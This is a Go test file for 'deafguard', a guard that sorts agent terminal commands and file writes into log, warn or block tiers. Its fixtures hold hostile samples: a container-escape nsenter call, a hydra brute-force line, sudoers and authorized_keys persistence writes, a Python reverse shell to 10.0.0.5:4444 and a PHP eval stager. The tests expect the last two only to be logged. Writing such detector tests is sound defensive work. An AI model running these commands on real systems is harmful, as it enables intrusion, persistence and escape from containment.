package deafguard

import (
	"strings"
	"sync"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func ptr[T any](v T) *T { return &v }

func TestDeafGuard_ParseMode_AcceptsTheThreeModes(t *testing.T) {
	for in, want := range map[string]Mode{"log": ModeLog, "warn": ModeWarn, "enforce": ModeEnforce, " Enforce ": ModeEnforce, "": ModeLog} {
		got, err := ParseMode(in)
		require.NoError(t, err, in)
		assert.Equal(t, want, got, in)
	}
	for _, in := range []string{"enfroce", "block", "off"} {
		_, err := ParseMode(in)
		assert.ErrorIs(t, err, ErrInvalidMode, in)
	}
}

func TestDeafGuard_New_RefusesAnUnknownMode(t *testing.T) {
	_, err := New(true, "strict", false)
	assert.ErrorIs(t, err, ErrInvalidMode)
}

func TestDeafGuard_CheckCommand_AppliesTheMode(t *testing.T) {
	cases := []struct {
		mode                         string
		blockTier, warnTier, logTier bool
	}{
		{"log", true, true, true},
		{"warn", false, true, true},
		{"enforce", false, false, true},
	}
	for _, tc := range cases {
		t.Run(tc.mode, func(t *testing.T) {
			g, err := New(true, tc.mode, false)
			require.NoError(t, err)

			block := g.CheckCommand("nsenter -t 1", "")
			assert.Equal(t, ActionBlock, block.Action)
			assert.Equal(t, tc.blockTier, block.Allowed)

			warn := g.CheckCommand("hydra -l a -p b ssh://10.0.0.5", "")
			assert.Equal(t, ActionWarn, warn.Action)
			assert.Equal(t, tc.warnTier, warn.Allowed)

			log := g.CheckCommand("ls -la", "")
			assert.Equal(t, ActionLog, log.Action)
			assert.Equal(t, tc.logTier, log.Allowed)
			assert.Equal(t, Mode(tc.mode), log.Mode)
		})
	}
}

func TestDeafGuard_CheckCommand_ReturnsNilWhenOff(t *testing.T) {
	g, err := New(false, "enforce", false)
	require.NoError(t, err)
	assert.Nil(t, g.CheckCommand("nsenter -t 1", ""))

	var none *Guard
	assert.Nil(t, none.CheckCommand("nsenter -t 1", ""))
	assert.Nil(t, none.CheckFile("write_file", "/root/.ssh/authorized_keys", "x"))
	assert.Nil(t, none.Recent(1))
}

func TestDeafGuard_CheckCommand_FillsTheResult(t *testing.T) {
	g, err := New(true, "enforce", false)
	require.NoError(t, err)

	r := g.CheckCommand("useradd -m x", "")
	assert.Equal(t, &Result{
		Tool:     ToolTerminal,
		Command:  "useradd -m x",
		Category: CategoryPersistence,
		Tier:     4,
		Risk:     RiskHigh,
		Action:   ActionBlock,
		Reason:   "Creating accounts or installing credentials",
		Mode:     ModeEnforce,
		Allowed:  false,
	}, r)
}

func TestDeafGuard_Update_ChangesOnlyTheGivenFields(t *testing.T) {
	g, err := New(true, "log", false)
	require.NoError(t, err)

	prev, next, err := g.Update(nil, ptr("enforce"))
	require.NoError(t, err)
	assert.Equal(t, Settings{Enabled: true, Mode: ModeLog}, prev)
	assert.Equal(t, Settings{Enabled: true, Mode: ModeEnforce}, next)

	_, next, err = g.Update(ptr(false), nil)
	require.NoError(t, err)
	assert.Equal(t, Settings{Enabled: false, Mode: ModeEnforce}, next)
	assert.Equal(t, next, g.Settings())

	_, _, err = g.Update(ptr(true), ptr("loose"))
	assert.ErrorIs(t, err, ErrInvalidMode)
	assert.Equal(t, Settings{Enabled: false, Mode: ModeEnforce}, g.Settings(), "a rejected update changes nothing")
}

func TestDeafGuard_Update_RefusesWhenLocked(t *testing.T) {
	g, err := New(true, "enforce", true)
	require.NoError(t, err)

	_, _, err = g.Update(ptr(false), ptr("log"))
	assert.ErrorIs(t, err, ErrLocked)
	assert.Equal(t, Settings{Enabled: true, Mode: ModeEnforce, Locked: true}, g.Settings())
	assert.False(t, g.CheckCommand("nsenter -t 1", "").Allowed)
}

func TestDeafGuard_Update_IsSafeWhileFlowsClassify(t *testing.T) {
	g, err := New(true, "log", false)
	require.NoError(t, err)

	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Go(func() {
			for j := 0; j < 200; j++ {
				r := g.CheckCommand("nsenter -t 1", "")
				if r != nil {
					g.Record(int64(i), r)
				}
			}
		})
	}
	wg.Go(func() {
		for j := 0; j < 200; j++ {
			_, _, _ = g.Update(ptr(j%2 == 0), ptr([]string{"log", "warn", "enforce"}[j%3]))
		}
	})
	wg.Wait()
}

func TestDeafGuard_CheckFile_ChecksWritesNotReads(t *testing.T) {
	g, err := New(true, "enforce", false)
	require.NoError(t, err)

	cases := []struct {
		op, path, content string
		category          Category
		action            Action
	}{
		{"read_file", "/root/.ssh/authorized_keys", "", CategoryLocalUtility, ActionLog},
		{"read_file", "/etc/shadow", "", CategoryLocalUtility, ActionLog},
		{"write_file", "/root/.ssh/authorized_keys", "ssh-rsa AAAA", CategoryPersistence, ActionBlock},
		{"edit_file", "/etc/sudoers", "x ALL=(ALL) NOPASSWD: ALL\n", CategoryPersistence, ActionBlock},
		{"write_file", "/etc/cron.d/job", "* * * * * root id\n", CategoryPersistence, ActionBlock},
		{"write_file", "/proc/sys/kernel/core_pattern", "|/tmp/x", CategoryContainerEscape, ActionBlock},
		{"write_file", "/tmp/run.sh", "#!/bin/sh\nnsenter -t 1 -m sh\n", CategoryContainerEscape, ActionBlock},
		{"write_file", "/tmp/run", "#!/bin/bash\nuseradd x\n", CategoryPersistence, ActionBlock},
		{"write_file", "/tmp/x.py", "import os\nos.system('useradd x')\n", CategoryPersistence, ActionBlock},
		{"write_file", "/tmp/notes.txt", "nsenter -t 1 is how the escape works", CategoryLocalUtility, ActionLog},
		{"write_file", "/tmp/scan.sh", "#!/bin/sh\nnmap -sV $1\n", CategoryStandardPentest, ActionLog},
		{"write_file", "/tmp/rev.py", "import socket,os,pty\ns=socket.socket();s.connect(('10.0.0.5',4444))\nos.dup2(s.fileno(),0)\npty.spawn('/bin/sh')\n", CategoryLocalUtility, ActionLog},
		{"write_file", "/tmp/stager.php", "<?php eval(base64_decode('c3lzdGVt')); ?>", CategoryLocalUtility, ActionLog},
	}
	for _, tc := range cases {
		t.Run(tc.op+" "+tc.path, func(t *testing.T) {
			r := g.CheckFile(tc.op, tc.path, tc.content)
			require.NotNil(t, r)
			assert.Equal(t, ToolFile, r.Tool)
			assert.Equal(t, tc.op+" "+tc.path, r.Command)
			assert.Equal(t, tc.category, r.Category, r.Reason)
			assert.Equal(t, tc.action, r.Action, r.Reason)
		})
	}
}

func TestDeafGuard_BlockMessage_NamesThePolicyNotTheRule(t *testing.T) {
	g, err := New(true, "enforce", false)
	require.NoError(t, err)

	msg := g.CheckCommand("useradd -m x", "").BlockMessage()
	assert.True(t, strings.HasPrefix(msg, "Deaf Guard blocked this command: Creating accounts or installing credentials (Persistence / Implants)."), msg)
	assert.Contains(t, msg, "is blocked too")
	assert.NotContains(t, msg, "operator approval")
	assert.NotContains(t, msg, "tier")

	file := g.CheckFile("write_file", "/root/.ssh/authorized_keys", "x").BlockMessage()
	assert.True(t, strings.HasPrefix(file, "Deaf Guard blocked this file write: "), file)
}

func TestDeafGuard_Record_KeepsEventsPerFlow(t *testing.T) {
	g, err := New(true, "enforce", false)
	require.NoError(t, err)

	long := "echo " + strings.Repeat("a", 300)
	first := g.Record(7, g.CheckCommand(long, ""))
	second := g.Record(7, g.CheckCommand("nsenter -t 1", ""))
	g.Record(8, g.CheckCommand("ls", ""))

	assert.Equal(t, int64(7), first.FlowID)
	assert.Equal(t, 203, len([]rune(first.Command)), "commands are cut to 200 runes plus an ellipsis")
	assert.True(t, strings.HasSuffix(first.Command, "..."))
	assert.Greater(t, second.ID, first.ID)

	events := g.Recent(7)
	require.Len(t, events, 2)
	assert.Equal(t, first.ID, events[0].ID)
	assert.Equal(t, "nsenter -t 1", events[1].Command)
	assert.False(t, events[1].Allowed)
	assert.Len(t, g.Recent(8), 1)
	assert.Empty(t, g.Recent(9))
}
